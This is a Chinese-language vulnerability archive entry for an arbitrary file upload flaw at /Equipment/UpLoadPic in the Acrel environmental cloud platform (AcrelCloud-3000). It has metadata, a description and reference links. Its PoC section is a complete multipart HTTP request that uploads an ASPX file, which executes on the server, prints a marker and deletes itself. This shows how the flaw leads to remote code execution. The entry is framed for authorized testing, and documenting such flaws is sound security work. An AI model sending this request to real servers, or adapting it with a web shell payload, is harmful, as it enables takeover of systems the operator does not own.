---
title: 安科瑞智能环保云平台 /Equipment/UpLoadPic 文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: ''
product: 安科瑞智能环保云平台
published: '2026-03-27'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/SaYncU6PRXmdZO0L17Njl3rv6GF8dNTZcuwWtxSzfnJu5IO6HGmmyGGoJNMHz-kyzORM3FhK813I_SrOs7BOSxL2KuTyc-fBqDCqNNy8tYtzj_v6Bex1uMITS8kiTPJ00A
references:
- https://cn-sec.com/archives/3968020.html
- https://cn.t00ls.com/articles-73059.html
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/eeeeeeeeee-code/POC
---

# 安科瑞智能环保云平台 /Equipment/UpLoadPic 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SaYncU6PRXmdZO0L17Njl3rv6GF8dNTZcuwWtxSzfnJu5IO6HGmmyGGoJNMHz-kyzORM3FhK813I_SrOs7BOSxL2KuTyc-fBqDCqNNy8tYtzj_v6Bex1uMITS8kiTPJ00A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：安科瑞智能环保云平台
- **收录日期**：2026-03-27
- **PoC 状态**：Public

## 描述

安科瑞智能环保云平台（AcrelCloud-3000）存在任意文件上传漏洞，该平台未对上传文件的类型、后缀名等进行有效校验与过滤，攻击者可通过平台 / Equipment/UpLoadPic 接口上传恶意脚本文件，上传成功后访问对应文件路径即可执行远程代码，进而控制整个服务器。

## PoC

```http
POST /Equipment/UpLoadPic HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary8dc12234dcef
Content-Length: 320
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Connection: close
Accept-Encoding: gzip

------WebKitFormBoundary8dc12234dcef
Content-Disposition: form-data; name="file"; filename="Ec123272.aspx"
Content-Type: text/asp

<%@ Page Language="C#"%><%@ Import Namespace="System.IO"%><% Response.Write("7236c3ca");File.Delete(Server.MapPath(Request.Url.AbsolutePath)); %>
------WebKitFormBoundary8dc12234dcef--
```

独立文件：[`pocs/2026/2026_安科瑞智能环保云平台-equipment-uploadpic-文件上传漏洞.http`](../../pocs/2026/2026_安科瑞智能环保云平台-equipment-uploadpic-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/3968020.html
- https://cn.t00ls.com/articles-73059.html
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/eeeeeeeeee-code/POC
